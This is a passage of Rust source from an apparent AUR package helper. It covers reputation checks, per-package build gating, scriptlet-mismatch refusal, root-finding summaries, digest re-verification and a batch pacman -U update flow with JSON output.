    outcome: lar_lib::reputation::ConsultationOutcome,
    cause: Option<String>,
}

#[allow(
    clippy::print_stderr,
    reason = "required-mode warning shares the CLI stderr warnings in this fn's callers"
)]
fn warn_reputation_required_local() {
    eprintln!(
        "warning: network.reputation_required is set but \
         network.trust_root is empty; reputation stays local \
         (no verified payload will be consulted)"
    );
}

/// Build-path required gate (D4 adopted): refuse (named cause, no
/// build/install) when required mode demands a verified payload and the
/// attempted consultation failed; warn-and-stay-local when required mode
/// is on without a trust root; proceed untouched otherwise (default-off
/// is byte-identical to the pre-knob behaviour).
fn enforce_reputation_required(
    package: &str,
    cfg: &Config,
    consulted: &ConsultedReputation,
) -> anyhow::Result<()> {
    use lar_lib::reputation::RequiredDecision;
    match lar_lib::reputation::reputation_required_decision(cfg, consulted.outcome) {
        RequiredDecision::Proceed => Ok(()),
        RequiredDecision::WarnLocal => {
            warn_reputation_required_local();
            Ok(())
        }
        RequiredDecision::Refuse => {
            let cause = consulted.cause.as_deref().unwrap_or("no verified payload");
            anyhow::bail!(
                "reputation required (network.reputation_required=true) but \
                 consultation failed for {package}: {cause}; refusing to build \
                 (fail-closed)"
            );
        }
    }
}

/// Inspect-path counterpart: same decision, but inspection only warns —
/// the local report (with trust signals) still prints.
fn note_reputation_required_for_inspect(
    package: &str,
    cfg: &Config,
    consulted: &ConsultedReputation,
) {
    use lar_lib::reputation::RequiredDecision;
    match lar_lib::reputation::reputation_required_decision(cfg, consulted.outcome) {
        RequiredDecision::Proceed => {}
        RequiredDecision::WarnLocal => warn_reputation_required_local(),
        RequiredDecision::Refuse => {
            let cause = consulted.cause.as_deref().unwrap_or("no verified payload");
            eprintln!(
                "warning: reputation required (network.reputation_required=true) but \
                 consultation failed for {package}: {cause}; showing local \
                 inspection (a build would refuse)"
            );
        }
    }
}

// Remote input only when the user configured a trust root. Failures stay
// local in the returned report; the caller applies the required-mode
// gate (build refuses, inspect warns) via the outcome/cause carried here.
async fn consult_reputation(
    package: &str,
    version: &str,
    staged_hash: &str,
    report: lar_lib::security::AnalysisReport,
    cfg: &Config,
) -> ConsultedReputation {
    use lar_lib::reputation::ConsultationOutcome;
    if !cfg.network.online_checks || cfg.network.trust_root.is_empty() {
        return ConsultedReputation {
            report,
            outcome: ConsultationOutcome::NotAttempted,
            cause: None,
        };
    }
    if version.is_empty() {
        // Without the AUR version a response cannot be bound to this request,
        // so stay local instead of accepting an unbound verdict (H4).
        eprintln!("reputation skipped: AUR version unavailable");
        return ConsultedReputation {
            report,
            outcome: ConsultationOutcome::Failed,
            cause: Some("AUR version unavailable (cannot bind a response)".to_owned()),
        };
    }
    // F8: the request hash is the staged-set hash, not a PKGBUILD-only
    // sha256. `known_good_hash` on the wire is the same recipe (see
    // `reputation.rs` module docs).
    let hash = staged_hash;
    // Same configured timeout as the AUR client (F12): one knob governs
    // every network call LAR makes.
    let view = match lar_lib::reputation::fetch_verified_with_timeout(
        &cfg.network.reputation_url,
        &cfg.network.trust_root,
        package,
        version,
        hash,
        aur::effective_timeout(cfg.network.timeout_secs),
    )
    .await
    {
        Ok(v) => v,
        Err(e) => {
            eprintln!("reputation unavailable: {e}");
            return ConsultedReputation {
                report,
                outcome: ConsultationOutcome::Failed,
                cause: Some(e.to_string()),
            };
        }
    };
    let merged = lar_lib::reputation::merge(report, &view);
    ConsultedReputation {
        report: lar_lib::reputation::confirm_hash(merged, &view, hash),
        outcome: ConsultationOutcome::Verified,
        cause: None,
    }
}

fn installed_foreign_packages() -> anyhow::Result<Vec<(String, String)>> {
    let out = std::process::Command::new(lar_lib::pacman::tool_path("pacman"))
        .arg("-Qm")
        .output()?;
    if !out.status.success() {
        anyhow::bail!("pacman -Qm failed");
    }
    let text = String::from_utf8_lossy(&out.stdout);
    Ok(text.lines().filter_map(aur::parse_qm_line).collect())
}

/// Unique-enough id for one batch run's retained directory
/// (`<pid>-<nanos>`; sanitized again by `aur::retained_run_dir`).
fn update_run_id() -> String {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    format!("{}-{nanos}", std::process::id())
}

/// Plan-time VCS HEAD resolution for one `-vcs`/`-git` candidate
/// (Generator N): fetch the staged PKGBUILD, take the first git source
/// URL, and resolve repo `HEAD` with `git ls-remote`. Any failure —
/// RPC/cgit fetch, parse, no git source, ls-remote itself — prints a
/// loud warning and returns `None`; the caller then proceeds with the
/// package as a normal candidate. Tracking never blocks an update.
/// Returns `(head, pkgbuild_hash)` (F9): the hash binds this resolution
/// to the exact plan-time PKGBUILD, so the post-install record can
/// reuse it only when the built PKGBUILD hashes identically.
async fn plan_vcs_head(name: &str, cfg: &Config) -> Option<(String, String)> {
    let timeout = cfg.network.timeout_secs;
    let fetched = (async move {
        let info = aur::info_timeout(name, timeout)
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))?;
        let base = aur::base_or_name(&info);
        aur::fetch_pkgbuild_for_base_timeout(&base, timeout)
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))
    })
    .await;
    let raw = match fetched {
        Ok(raw) => raw,
        Err(e) => {
            eprintln!(
                "update: {name} WARNING: VCS check failed ({e:#}); \
                 proceeding as a normal candidate"
            );
            return None;
        }
    };
    let parsed = match lar_lib::pkgbuild::Pkgbuild::parse(&raw) {
        Ok(parsed) => parsed,
        Err(e) => {
            eprintln!(
                "update: {name} WARNING: VCS check failed (staged PKGBUILD \
                 did not parse: {e}); proceeding as a normal candidate"
            );
            return None;
        }
    };
    let Some(url) = aur::vcs_repo_url(&parsed.sources) else {
        eprintln!(
            "update: {name} WARNING: VCS check found no git source in the \
             staged PKGBUILD; proceeding as a normal candidate"
        );
        return None;
    };
    let pkgbuild_hash = analyzer::staged_set_hash(&[("PKGBUILD", raw.as_bytes())]);
    match aur::ls_remote_head(&url, timeout).await {
        Ok(head) => Some((head, pkgbuild_hash)),
        Err(e) => {
            eprintln!(
                "update: {name} WARNING: git ls-remote failed for {url} ({e}); \
                 proceeding as a normal candidate (VCS tracking never blocks an update)"
            );
            None
        }
    }
}

/// Batch root-gate refusal for one built package: `Some(reason)` when
/// any artifact's embedded scriptlet mismatches the analyzed staged
/// `.install` or was never analyzed. Such packages are never installed
/// in a batch (fail-closed, Generator I) — no summary confirm can
/// override a refusal. Findings short of refusal are *not* refusals
/// here; they are covered by the summary confirm.
fn root_gate_refusal(built: &BuiltPackage) -> Option<String> {
    for report in &built.reports {
        use lar_lib::package::GateDecision;
        match lar_lib::package::gate_decision(report, false) {
            GateDecision::RefuseScriptletMismatch {
                embedded_sha256,
                staged_sha256,
            } => {
                return Some(format!(
                    "root-gate-refused: embedded .INSTALL in {} does not match \
                     the analyzed staged .install (embedded sha256 \
                     {embedded_sha256} != staged sha256 {staged_sha256}); \
                     refusing to install",
                    report.artifact.display()
                ));
            }
            GateDecision::RefuseNewScriptlet { embedded_sha256 } => {
                return Some(format!(
                    "root-gate-refused: {} embeds a .INSTALL scriptlet \
                     (sha256 {embedded_sha256}) that was never analyzed; \
                     refusing to install",
                    report.artifact.display()
                ));
            }
            GateDecision::Pass | GateDecision::ConfirmRequired => {}
        }
    }
    None
}

/// One-line Generator I findings detail for the batch summary (empty
/// when every artifact is clean).
fn root_findings_detail(built: &BuiltPackage) -> String {
    let mut parts: Vec<String> = Vec::new();
    for report in &built.reports {
        if lar_lib::package::gate_decision(report, false)
            != lar_lib::package::GateDecision::ConfirmRequired
        {
            continue;
        }
        let mut items: Vec<String> = Vec::new();
        if !report.setuid_paths.is_empty() {
            items.push(format!("setuid [{}]", report.setuid_paths.join(", ")));
        }
        if !report.setgid_paths.is_empty() {
            items.push(format!("setgid [{}]", report.setgid_paths.join(", ")));
        }
        if !report.capability_paths.is_empty() {
            items.push(format!(
                "capabilities (setcap) [{}]",
                report.capability_paths.join(", ")
            ));
        }
        if !report.sensitive_payloads.is_empty() {
            let items_text: Vec<String> = report
                .sensitive_payloads
                .iter()
                .map(|p| format!("{} ({})", p.path, p.kind.label()))
                .collect();
            items.push(format!("sensitive payloads [{}]", items_text.join(", ")));
        }
        let label = report
            .artifact
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_else(|| report.artifact.display().to_string());
        parts.push(format!("{label}: {}", items.join("; ")));
    }
    if parts.is_empty() {
        String::new()
    } else {
        format!("root findings: {}", parts.join("; "))
    }
}

/// Removes a per-package retained dir for a package whose build phase
/// never completed. No completed build means no completed retain copy
/// (declines and early refusals create nothing; a failed copy may
/// leave a partial set) — a partial set must not be mistaken for
/// retained, installable artifacts. Successfully built packages are
/// governed by the other rule: kept on decline/failure, removed only
/// after a successful install.
fn cleanup_partial_retain(dir: &std::path::Path) {
    let _ = std::fs::remove_dir_all(dir);
}

/// Query-only update listing — the `-Qua` auto-updater contract
/// (CachyOS cachy-update and friends): stdout carries exactly one
/// `name old -> new` line per strictly-newer foreign package and
/// nothing else; every diagnostic goes to stderr. Never builds,
/// installs, prompts, or writes config. Exit 0 on success whether
/// updates exist or not: an auto-updater reads any nonzero exit as
/// "no AUR updates" (it discards stderr), so a failure here must
/// stay loud for a human and never masquerade as an empty list.
async fn updates_flow(json: bool, cfg: &Config) -> anyhow::Result<()> {
    let installed = installed_foreign_packages()?;
    if installed.is_empty() {
        eprintln!("updates: no foreign packages installed");
        if json {
            print_updates_json(&[], &[])?;
        }
        return Ok(());
    }
    let names: Vec<String> = installed.iter().map(|(n, _)| n.clone()).collect();
    // debt: batches of 50 keep URLs short; pacman -Qm lists are small
    let mut remote: std::collections::HashMap<String, String> = std::collections::HashMap::new();
    for chunk in names.chunks(50) {
        let pkgs = aur::info_many_timeout(chunk, cfg.network.timeout_secs)
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))?;
        for p in pkgs {
            remote.insert(p.name.clone(), p.version.clone());
        }
    }
    for (name, ver) in &installed {
        if !remote.contains_key(name) {
            eprintln!("updates: {name} {ver} — not in AUR, skipping");
        }
    }
    // Downgrade-shaped and not-in-AUR packages are stderr diagnostics
    // only: the stdout contract is strictly `name old -> new` update
    // lines (what yay/paru `-Qua` and cachy-update's parser expect).
    let downgrades = aur::downgrade_shaped(&installed, &remote);
    for d in &downgrades {
        eprintln!(
            "updates: {} installed {} > AUR {} (downgrade-shaped; not updating)",
            d.name, d.installed, d.available
        );
    }
    let candidates = aur::plan_updates(&installed, &remote);
    if json {
        print_updates_json(&candidates, &downgrades)?;
    } else {
        for c in &candidates {
            println!("{}", aur::qua_line(c));
        }
    }
    Ok(())
}

/// The `updates --json` document: one object with the update list,
/// the downgrade-shaped diagnostics, and counts — the same
/// single-document discipline as update's `{results,summary}`.
fn print_updates_json(
    candidates: &[aur::UpdateCandidate],
    downgrades: &[aur::UpdateCandidate],
) -> anyhow::Result<()> {
    let rows = |items: &[aur::UpdateCandidate]| -> Vec<serde_json::Value> {
        items
            .iter()
            .map(|c| {
                serde_json::json!({
                    "package": c.name,
                    "installed": c.installed,
                    "available": c.available,
                })
            })
            .collect()
    };
    let doc = serde_json::json!({
        "updates": rows(candidates),
        "downgrade_shaped": rows(downgrades),
        "summary": {
            "total": candidates.len(),
            "downgrade_shaped": downgrades.len(),
        },
    });
    println!("{}", serde_json::to_string_pretty(&doc)?);
    Ok(())
}

/// Real update loop (C2, restructured by Generator N — batch-then-install):
/// plan candidates by version (and, for `-vcs`/`-git` names, by HEAD
/// movement at plan time), build every candidate through the build-only
/// core sequentially with per-package failure isolation, print one
/// summary (verdicts, Generator I findings, downgrade-shaped packages),
/// then — after ONE summary confirm — install everything with a single
/// `pacman -U` transaction. Repository packages are not touched (no
/// database sync/upgrade — that remains `pacman -Syu`), so this is not
/// yay-equivalent. One package's failure — fetch, gate, build, or the
/// batch install — is reported and counted, never fatal to the rest of
/// the run (O4); the command exits non-zero at the end if anything
/// failed (the historical exit contract).
async fn update_flow(json: bool, noconfirm: bool, cfg: &Config) -> anyhow::Result<()> {
    // F6: pre-accounting infrastructure failures emit the one
    // early-error batch document in `--json` mode (exit unchanged).
    let installed = match installed_foreign_packages() {
        Ok(installed) => installed,
        Err(e) => {
            if json {
                print_update_json_error(&e.to_string())?;
            }
            return Err(e);
        }
    };
    if installed.is_empty() {
        eprintln!("update: no foreign packages installed");
        if json {
            print_update_json(&aur::BatchUpdateSummary::default(), &[])?;
        }
        return Ok(());
    }
    let names: Vec<String> = installed.iter().map(|(n, _)| n.clone()).collect();
    // debt: batches of 50 keep URLs short; pacman -Qm lists are small
    let mut remote: std::collections::HashMap<String, String> = std::collections::HashMap::new();
    for chunk in names.chunks(50) {
        let pkgs = match aur::info_many_timeout(chunk, cfg.network.timeout_secs).await {
            Ok(pkgs) => pkgs,
            Err(e) => {
                if json {
                    print_update_json_error(&e.to_string())?;
                }
                return Err(anyhow::anyhow!("{e}"));
            }
        };
        for p in pkgs {
            remote.insert(p.name.clone(), p.version.clone());
        }
    }
    for (name, ver) in &installed {
        if !remote.contains_key(name) {
            eprintln!("update: {name} {ver} — not in AUR, skipping");
        }
    }
    // Downgrade-shaped packages are reported, never silent (F11): an
    // installed version newer than AUR reads as a takeover-shaped revert
    // a user should see, even though nothing is installed. They are
    // recorded for the batch summary below and never built/installed.
    let downgrades = aur::downgrade_shaped(&installed, &remote);
    for d in &downgrades {
        eprintln!(
            "update: {} installed {} > AUR {} (downgrade-shaped; not updating)",
            d.name, d.installed, d.available
        );
    }
    let candidates = aur::plan_updates(&installed, &remote);
    if candidates.is_empty() {
        eprintln!("update: everything up to date");
        if json {
            let mut empty = aur::BatchUpdateSummary::default();
            empty.record_downgrade_shaped(&downgrades);
            print_update_json(&empty, &[])?;
        }
        return Ok(());
    }
    // Retained area for this run: built artifacts are copied here per
    // package and kept on disk until the batch install decides.
    let run_dir = aur::retained_run_dir(&update_run_id());
    eprintln!(
        "update: building {} candidate(s); built artifacts are retained \
         on disk in {} until the batch install (disk-space note: \
         packages are kept until a successful install cleans them up; \
         delete the directory to reclaim the space)",
        candidates.len(),
        run_dir.display()
    );
    let mut summary = aur::BatchUpdateSummary::default();
    // D6(1): per-candidate analyzed reports captured for the single
    // `--json` document's `report` fields (redacted at build time).
    let mut reports: Vec<(String, lar_lib::security::AnalysisReport)> = Vec::new();
    let mut ready: Vec<BuiltPackage> = Vec::new();
    for cand in &candidates {
        eprintln!(
            "update: {} {} -> {}",
            cand.name, cand.installed, cand.available
        );
        // VCS tracking at plan time (Generator N): an unchanged HEAD
        // skips the package before any diff or build; a changed/missing
        // record proceeds (the observed HEAD is recorded only after a
        // successful install); a failed ls-remote already warned in
        // `plan_vcs_head` and proceeds as a normal candidate.
        let mut vcs_head: Option<String> = None;
        let mut plan_vcs_hash: Option<String> = None;
        if aur::is_vcs_candidate_name(&cand.name) {
            if let Some((head, plan_hash)) = plan_vcs_head(&cand.name, cfg).await {
                plan_vcs_hash = Some(plan_hash);
                let stored = aur::read_vcs_head(&cand.name);
                match aur::decide_vcs(stored.as_deref(), Some(&head)) {
                    aur::VcsDecision::Unchanged { commit } => {
                        eprintln!(
                            "update: {} up to date (commit {} unchanged)",
                            cand.name,
                            aur::short_commit(&commit)
                        );
                        summary.record(aur::BatchPackageResult::new(
                            cand.name.clone(),
                            cand.installed.clone(),
                            cand.available.clone(),
                            aur::BatchOutcomeKind::VcsUnchanged,
                            aur::short_commit(&commit),
                        ));
                        continue;
                    }
                    aur::VcsDecision::Changed { stored, current } => {
                        eprintln!(
                            "update: {} VCS commit changed ({} -> {}); updating",
                            cand.name,
                            aur::short_commit(&stored),
                            aur::short_commit(&current)
                        );
                    }
                    aur::VcsDecision::NoRecord { current } => {
                        eprintln!(
                            "update: {} no stored VCS commit; HEAD {} will be \
                             recorded after a successful install",
                            cand.name,
                            aur::short_commit(&current)
                        );
                    }
                    aur::VcsDecision::Unknown => {
                        eprintln!(
                            "update: {} VCS HEAD unknown; proceeding as a \
                             normal candidate",
                            cand.name
                        );
                    }
                }
                vcs_head = Some(head);
            }
        }
        // J2: the whole-tree diff vs the cached baseline is printed
        // inside the build-only core, from the re-resolved staged set,
        // before its gated prompts — no separate fetch here, and the
        // diff shown is the diff of the set actually built.
        let retain_dir = run_dir.join(aur::cache_file_name(&cand.name));
        let expectation = UpdateExpectation {
            installed: cand.installed.clone(),
            candidate: cand.available.clone(),
        };
        let mut captured_report: Option<lar_lib::security::AnalysisReport> = None;
        let build_outcome = build_only_logged(
            &cand.name,
            cfg,
            json,
            noconfirm,
            Some(&expectation),
            Some(&retain_dir),
            &mut captured_report,
        )
        .await;
        if let Some(report) = captured_report {
            reports.push((cand.name.clone(), report));
        }
        match build_outcome {
            Ok(BuildPhaseOutcome::Built(mut built)) => {
                // F9: bind the record to the BUILT PKGBUILD. Reuse the
                // plan resolution only when the hashes match (and it
                // exists); otherwise resolve HEAD from the built
                // PKGBUILD's own git URL now, and let
                // `aur::vcs_record_head` decide what may be recorded —
                // a plan HEAD is never stamped onto a different build.
                let mut built_head: Option<String> = None;
                if aur::is_vcs_candidate_name(&cand.name) {
                    let same_pkgbuild =
                        plan_vcs_hash.as_deref() == Some(built.pkgbuild_hash.as_str());
                    if !(same_pkgbuild && vcs_head.is_some()) {
                        if let Some(url) = built.vcs_repo_url.as_deref() {
                            match aur::ls_remote_head(url, cfg.network.timeout_secs).await {
                                Ok(head) => built_head = Some(head),
                                Err(e) => eprintln!(
                                    "update: {} WARNING: built-time git ls-remote failed \
                                     for {url} ({e}); no VCS HEAD will be recorded",
                                    cand.name
                                ),
                            }
                        }
                    }
                }
                built.vcs_head = aur::vcs_record_head(
                    vcs_head.as_deref(),
                    plan_vcs_hash.as_deref(),
                    &built.pkgbuild_hash,
                    built_head.as_deref(),
                );
                // Batch root policy (Generator I): a scriptlet
                // mismatch/new scriptlet refuses this package outright
                // (never installed, artifacts retained); other findings
                // are recorded for the summary and covered by the one
                // summary confirm below.
                if let Some(refusal) = root_gate_refusal(&built) {
                    if let Some(ctx) = built.pending.as_ref() {
                        log_pending(ctx, "ok".to_owned(), "blocked".to_owned());
                    }
                    eprintln!(
                        "update: {} {refusal}; built artifacts retained at {}",
                        cand.name,
                        retain_dir.display()
                    );
                    summary.record(aur::BatchPackageResult::new(
                        cand.name.clone(),
                        cand.installed.clone(),
                        cand.available.clone(),
                        aur::BatchOutcomeKind::Failed,
                        refusal,
                    ));
                    continue;
                }
                eprintln!(
                    "update: {} built; artifacts retained at {} (disk-space \
                     note: kept on disk until the batch install, then \
                     cleaned up)",
                    cand.name,
                    retain_dir.display()
                );
                let findings_detail = root_findings_detail(&built);
                summary.record(aur::BatchPackageResult::new(
                    cand.name.clone(),
                    cand.installed.clone(),
                    cand.available.clone(),
                    aur::BatchOutcomeKind::ReadyToInstall,
                    findings_detail,
                ));
                ready.push(*built);
            }
            Ok(BuildPhaseOutcome::Declined | BuildPhaseOutcome::SuspiciousDeclined) => {
                cleanup_partial_retain(&retain_dir);
                summary.record(aur::BatchPackageResult::new(
                    cand.name.clone(),
                    cand.installed.clone(),
                    cand.available.clone(),
                    aur::BatchOutcomeKind::Skipped,
                    "declined at prompt",
                ));
                eprintln!("update: {} skipped (declined at prompt)", cand.name);
            }
            // R3/D7: deps-consent and networked-retry declines keep
            // TODAY's per-package accounting in the batch (the old
            // `Err` arm: Failed, aggregate exit 1 if any failed);
            // only the standalone mapping to exit 11 is new.
            Ok(BuildPhaseOutcome::DepsDeclined(list)) => {
                cleanup_partial_retain(&retain_dir);
                let detail = format!(
                    "deps-declined: not installing missing build dependencies [{}] \
                     for {}; aborting before any makepkg run",
                    list.join(", "),
                    cand.name
                );
                summary.record(aur::BatchPackageResult::new(
                    cand.name.clone(),
                    cand.installed.clone(),
                    cand.available.clone(),
                    aur::BatchOutcomeKind::Failed,
                    detail.clone(),
                ));
                eprintln!("update: {} failed: {detail}; continuing", cand.name);
            }
            Ok(BuildPhaseOutcome::NetworkedRetryDeclined) => {
                cleanup_partial_retain(&retain_dir);
                let detail = format!(
                    "needs-network: declining labelled NETWORKED retry for {}; \
                     aborting (nothing installed, cache untouched)",
                    cand.name
                );
                summary.record(aur::BatchPackageResult::new(
                    cand.name.clone(),
                    cand.installed.clone(),
                    cand.available.clone(),
                    aur::BatchOutcomeKind::Failed,
                    detail.clone(),
                ));
                eprintln!("update: {} failed: {detail}; continuing", cand.name);
            }
            Ok(BuildPhaseOutcome::VersionNowNotNewer(resolved)) => {
                cleanup_partial_retain(&retain_dir);
                summary.record(aur::BatchPackageResult::new(
                    cand.name.clone(),
                    cand.installed.clone(),
                    cand.available.clone(),
                    aur::BatchOutcomeKind::Failed,
                    format!(
                        "resolved version {resolved} is not newer than \
                         installed {} (version changed since planning)",
                        cand.installed
                    ),
                ));
                eprintln!(
                    "update: {} resolved version {resolved} is not newer than \
                     installed {}; refusing (version changed since planning)",
                    cand.name, cand.installed
                );
            }
            Ok(BuildPhaseOutcome::BlockedMissing(missing)) => {
                cleanup_partial_retain(&retain_dir);
                summary.record(aur::BatchPackageResult::new(
                    cand.name.clone(),
                    cand.installed.clone(),
                    cand.available.clone(),
                    aur::BatchOutcomeKind::Failed,
                    format!("BLOCKED (no override for {})", missing.join(", ")),
                ));
                eprintln!(
                    "update: {} BLOCKED (no override for {}); skipping",
                    cand.name,
                    missing.join(", ")
                );
                eprintln!(
                    "use `lar override {} --rule <id> --once|--version|--hash` after review.",
                    cand.name
                );
            }
            Ok(BuildPhaseOutcome::UnknownRefused) => {
                cleanup_partial_retain(&retain_dir);
                summary.record(aur::BatchPackageResult::new(
                    cand.name.clone(),
                    cand.installed.clone(),
                    cand.available.clone(),
                    aur::BatchOutcomeKind::Failed,
                    "UNKNOWN verdict; refusing",
                ));
                eprintln!("update: {} UNKNOWN verdict; refusing, skipping", cand.name);
            }
            Err(e) => {
                cleanup_partial_retain(&retain_dir);
                let detail = format!("{e:#}")
                    .lines()
                    .next()
                    .unwrap_or("build failed")
                    .trim()
                    .to_owned();
                summary.record(aur::BatchPackageResult::new(
                    cand.name.clone(),
                    cand.installed.clone(),
                    cand.available.clone(),
                    aur::BatchOutcomeKind::Failed,
                    detail,
                ));
                eprintln!("update: {} failed: {e:#}; continuing", cand.name);
            }
        }
    }
    // Downgrade-shaped packages appear in the batch summary too
    // (reported above as detected); they were never built or installed.
    summary.record_downgrade_shaped(&downgrades);
    // F10: re-verify every retained artifact set against the digest
    // recorded at inspection, BEFORE the summary confirm and install —
    // a same-uid swap during the build/prompt window refuses just that
    // package (Failed accounting, retained dir kept and printed); all
    // other ready packages proceed unaffected.
    let mut verified_ready: Vec<BuiltPackage> = Vec::new();
    for built in ready {
        match aur::check_retained_digest(
            &built.package,
            built.artifact_digest.as_deref(),
            &built.artifacts,
        ) {
            Ok(()) => verified_ready.push(built),
            Err(detail) => {
                if let Some(ctx) = built.pending.as_ref() {
                    log_pending(ctx, "ok".to_owned(), "failed".to_owned());
                }
                let retained_at = built.retained_dir.as_ref().map_or_else(
                    || run_dir.display().to_string(),
                    |d| d.display().to_string(),
                );
                eprintln!(
                    "update: {} {detail}; built artifacts retained at {retained_at} \
                     (not installed; delete the directory to discard)",
                    built.package
                );
                summary.mark_ready_by_name(&built.package, aur::BatchOutcomeKind::Failed, &detail);
            }
        }
    }
    let ready = verified_ready;
    for line in summary.summary_lines() {
        eprintln!("{}", redact(&line));
    }
    if !ready.is_empty() {
        // ONE summary confirm for the whole batch (Generator N). The
        // Generator I interaction: when any built artifact carries
        // root findings (setuid/setgid/capability/sensitive payloads),
        // this confirm is the fresh root confirmation and
        // `--noconfirm` does NOT skip it; with no findings at all,
        // `--noconfirm` skips it like every other clean-path prompt.
        let has_root_findings = ready.iter().any(|built| {
            built.reports.iter().any(|report| {
                lar_lib::package::gate_decision(report, false)
                    == lar_lib::package::GateDecision::ConfirmRequired
            })
        });
        let confirmed = if noconfirm && !has_root_findings {
            true
        } else if has_root_findings {
            confirm(&format!(
                "Install {} built package(s) as root? Some ship \
                 setuid/setgid/capability paths or sensitive payloads \
                 listed in the summary above [y/N] ",
                ready.len()
            ))
        } else {
            confirm(&format!(
                "Install {} built package(s) as root? [y/N] ",
                ready.len()
            ))
        };
        if !confirmed {
            summary.mark_ready(
                aur::BatchOutcomeKind::Skipped,
                "declined at the summary confirm",
            );
            for built in &ready {
                if let Some(ctx) = built.pending.as_ref() {
                    log_pending(ctx, "ok".to_owned(), "declined".to_owned());
                }
            }
            eprintln!(
                "update: summary declined; nothing installed; built \
                 artifacts retained at {} (install manually with \
                 pacman -U, or delete the directory)",
                run_dir.display()
            );
        } else {
            // Sudo preflight exactly once for the batch, then ONE
            // `pacman -U` transaction carrying every retained artifact.
            let all_artifacts: Vec<std::path::PathBuf> = ready
                .iter()
                .flat_map(|built| built.artifacts.iter().cloned())
                .collect();
            let attempt = match lar_lib::pacman::preflight_auth_with_json_mode(json).await {
                Ok(()) => lar_lib::pacman::install_with_json_mode(&all_artifacts, json)
                    .await
                    .map_err(|e| e.to_string()),
                Err(e) => Err(e.to_string()),
            };
            match attempt {
                Ok(()) => {
                    summary.mark_ready(aur::BatchOutcomeKind::Installed, "");
                    for built in &ready {
                        if let Some(ctx) = built.pending.as_ref() {
                            log_pending(ctx, "ok".to_owned(), "ok".to_owned());
                        }
                        // Baselines (and VCS HEADs) are written only
                        // for packages the transaction actually
                        // installed — which, after a successful single
                        // `pacman -U`, is every ready package.
                        write_staged_cache(&built.package, &built.baseline_set);
                        if let Some(head) = &built.vcs_head {
                            if let Err(e) = aur::record_vcs_head(&built.package, head) {
                                eprintln!(
                                    "warning: could not record VCS commit for {}: {e}",
                                    built.package
                                );
                            }
                        }
                        if let Some(dir) = &built.retained_dir {
                            let _ = std::fs::remove_dir_all(dir);
                        }
                    }
                    // Removes the run dir only when nothing was kept
                    // (root-refused packages retain theirs); the
                    // updates parent goes too when it is empty.
                    let _ = std::fs::remove_dir(&run_dir);
                    if let Some(parent) = run_dir.parent() {
                        let _ = std::fs::remove_dir(parent);
                    }
                }
                Err(message) => {
                    summary.mark_ready(
                        aur::BatchOutcomeKind::Failed,
                        &format!("batch install failed: {message}"),
                    );
                    for built in &ready {
                        if let Some(ctx) = built.pending.as_ref() {
                            log_pending(ctx, "ok".to_owned(), "failed".to_owned());
                        }
                    }
                    eprintln!(
                        "update: batch install failed: {message}; nothing \
                         was installed from this batch; built artifacts \
                         retained at {}",
                        run_dir.display()
                    );
                }
            }
        }
    }
    eprintln!("{}", summary.counts_line());
    // D6(1): the single `--json` document for the whole invocation,
    // emitted before the failure bail so a failed run still yields
    // exactly one stdout document (the bail message goes to stderr).
    if json {
        print_update_json(&summary, &reports)?;
    }
    if summary.failed() > 0 {
        anyhow::bail!("update: {} package(s) failed (see above)", summary.failed());
    }
    Ok(())
}

/// Machine-readable outcome label for one batch result (D6(1) schema).
fn batch_outcome_label(kind: aur::BatchOutcomeKind) -> &'static str {
    match kind {
        aur::BatchOutcomeKind::ReadyToInstall => "ready-to-install",
        aur::BatchOutcomeKind::Installed => "installed",
        aur::BatchOutcomeKind::Skipped => "skipped",
        aur::BatchOutcomeKind::Failed => "failed",
        aur::BatchOutcomeKind::VcsUnchanged => "vcs-unchanged",
        aur::BatchOutcomeKind::DowngradeShaped => "downgrade-shaped",
    }
}

/// Builds the single `update --json` document (D6(1)):
///
/// ```json
/// {"results":[{"package":"…","installed_version":"…",
///   "available_version":"…","outcome":"installed|skipped|failed|
///   vcs-unchanged|downgrade-shaped|ready-to-install","detail":"…",
///   "report":{…redacted AnalysisReport…}}],
///  "summary":{"updated":N,"skipped":N,"failed":N,"downgrades":N,
///   "total":N}}
/// ```
///
/// `detail` is redacted like report excerpts; `report` is present
/// only for packages that were analyzed (omitted for e.g.
/// unchanged-VCS skips and downgrade-shaped entries). Counts come
/// from the existing [`aur::BatchUpdateSummary`] accounting
/// (`skipped` includes unchanged VCS heads). Pure: no I/O.
fn update_json_document(
    summary: &aur::BatchUpdateSummary,
    reports: &[(String, lar_lib::security::AnalysisReport)],
) -> serde_json::Value {
    let results: Vec<serde_json::Value> = summary
        .results
        .iter()
        .map(|r| {
            let mut obj = serde_json::json!({
                "package": r.name,
                "installed_version": r.installed,
                "available_version": r.available,
                "outcome": batch_outcome_label(r.kind),
                "detail": redact(&r.detail),
            });
            if let Some((_, report)) = reports.iter().find(|(name, _)| name == &r.name) {
                if let Ok(value) = serde_json::to_value(lar_lib::security::redacted_report(report))
                {
                    if let Some(map) = obj.as_object_mut() {
                        map.insert("report".to_owned(), value);
                    }
                }
            }
            obj
        })
        .collect();
    serde_json::json!({
        "results": results,
        "summary": {
            "updated": summary.updated(),
            "skipped": summary.skipped(),
            "failed": summary.failed(),
            "downgrades": summary.downgrades(),
            "total": summary.results.len(),
        },
    })
}

/// Prints the single `update --json` document to stdout. All prose
/// (version lines, review diffs, summary text) has already gone to
/// stderr by the accounting/print sites in `update_flow`.
fn print_update_json(
    summary: &aur::BatchUpdateSummary,
    reports: &[(String, lar_lib::security::AnalysisReport)],
) -> anyhow::Result<()> {
    println!(
        "{}",
        serde_json::to_string_pretty(&update_json_document(summary, reports))?
    );
    Ok(())
}

/// Early-error shape for `update --json` (reviewer-2 F6): the normal
/// batch document with empty results, all-zero summary counts, and one
/// top-level `"error"` naming the cause. Used when update bails before
/// per-package accounting exists (strict config refusal, `pacman -Qm`
/// failure, RPC `info` failure); exit codes are unchanged (nonzero via
/// the returned `Err`). Pure: no I/O.
fn update_json_error_document(message: &str) -> serde_json::Value {
    let mut doc = update_json_document(&aur::BatchUpdateSummary::default(), &[]);
    if let Some(map) = doc.as_object_mut() {
        map.insert(
            "error".to_owned(),
            serde_json::Value::String(message.to_owned()),
        );
    }
    doc
}

/// Prints the [`update_json_error_document`] shape as the run's single
/// stdout document.
